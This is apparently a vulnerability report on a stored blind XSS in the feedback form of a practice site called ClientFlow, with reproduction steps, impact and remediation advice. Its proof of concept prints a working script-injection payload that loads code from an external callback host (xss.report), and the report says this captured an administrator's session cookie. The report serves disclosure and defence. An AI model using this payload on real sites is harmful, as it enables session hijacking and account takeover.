## Title
Blind XSS - ClientFlow Account Management

## Description
A Stored Blind Cross-Site Scripting (XSS) vulnerability was discovered in the ClientFlow feedback submission feature. The Name and Your feedback fields accept user-controlled content that is stored and later processed through the administrative interface. When the submitted feedback is accessed by an administrator, the injected JavaScript executes and generates external callbacks.

**Affected URL:** https://clientflow.pwnedbox.site/feedback.php  
**Administrative URLs:**
- https://clientflow.pwnedbox.site/admin/feedback.php?id=1
- https://clientflow.pwnedbox.site/admin/dashboard.php

## Steps to Reproduce
1. Navigate to the ClientFlow feedback page.
2. Insert the supplied XSS payload into the Name and Your feedback fields.
3. Enter a valid email address and submit the form.
4. Allow the submitted feedback to be accessed through the administrative dashboard.
5. Monitor XSS.Report for callbacks originating from the administrative interface.

## POC (Proof of Concept)

**Target URL:** https://clientflow.pwnedbox.site/feedback.php

**HTTP Method:** POST

**Affected Fields:** Name and Your feedback.

**Payload:**
```html
'"><script src=https://xss.report/c/hakama6969></script>
```

**Request Parameters:**
- **Name:** `'"><script src=https://xss.report/c/hakama6969></script>`
- **Your feedback:** `'"><script src=https://xss.report/c/hakama6969></script>`
- **Email:** `test@gmail.com`

**Observed Result:**

The submitted feedback was stored and became visible through the administrative dashboard. When the administrator accessed the affected feedback entry, the injected script executed and generated callbacks on XSS.Report.

The supplied callback evidence identified two administrative pages:

- `https://clientflow.pwnedbox.site/admin/feedback.php?id=1`
- `https://clientflow.pwnedbox.site/admin/dashboard.php`

The callback report also contained a PHP session cookie value, indicating that session-cookie information was exposed during script execution. Successful session hijacking was not independently demonstrated.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/c66a5fb1-71c5-4808-9119-2e5b9cda5b8b" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/688399cb-0870-48d1-aaf9-7eceafda447a" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/b480a18c-bc54-4d75-a252-025b0d42e5c3" />

## Impact
An attacker could submit crafted feedback that triggers JavaScript execution when an administrator accesses the stored submission.

Potential consequences include:
- Execution of attacker-controlled JavaScript in the administrator's browser.
- Exposure of sensitive information available within the administrative interface.
- Disclosure of session-cookie information if the cookie is accessible to JavaScript.
- Potential unauthorized actions through the administrator's authenticated session.
- Possible session hijacking if the captured cookie is valid and reusable.

## Remediation
1. Apply context-aware output encoding to the Name and Your feedback fields before displaying their contents.
2. Treat all submitted feedback as untrusted data and prevent it from being rendered as executable HTML or JavaScript.
3. Use safe templating methods instead of inserting user-controlled content directly into HTML or DOM contexts.
4. Configure session cookies with the `HttpOnly`, `Secure`, and appropriate `SameSite` attributes.
5. Implement a restrictive Content Security Policy (CSP) to reduce the impact of injected scripts.
6. Review existing feedback entries and safely handle previously stored malicious content.
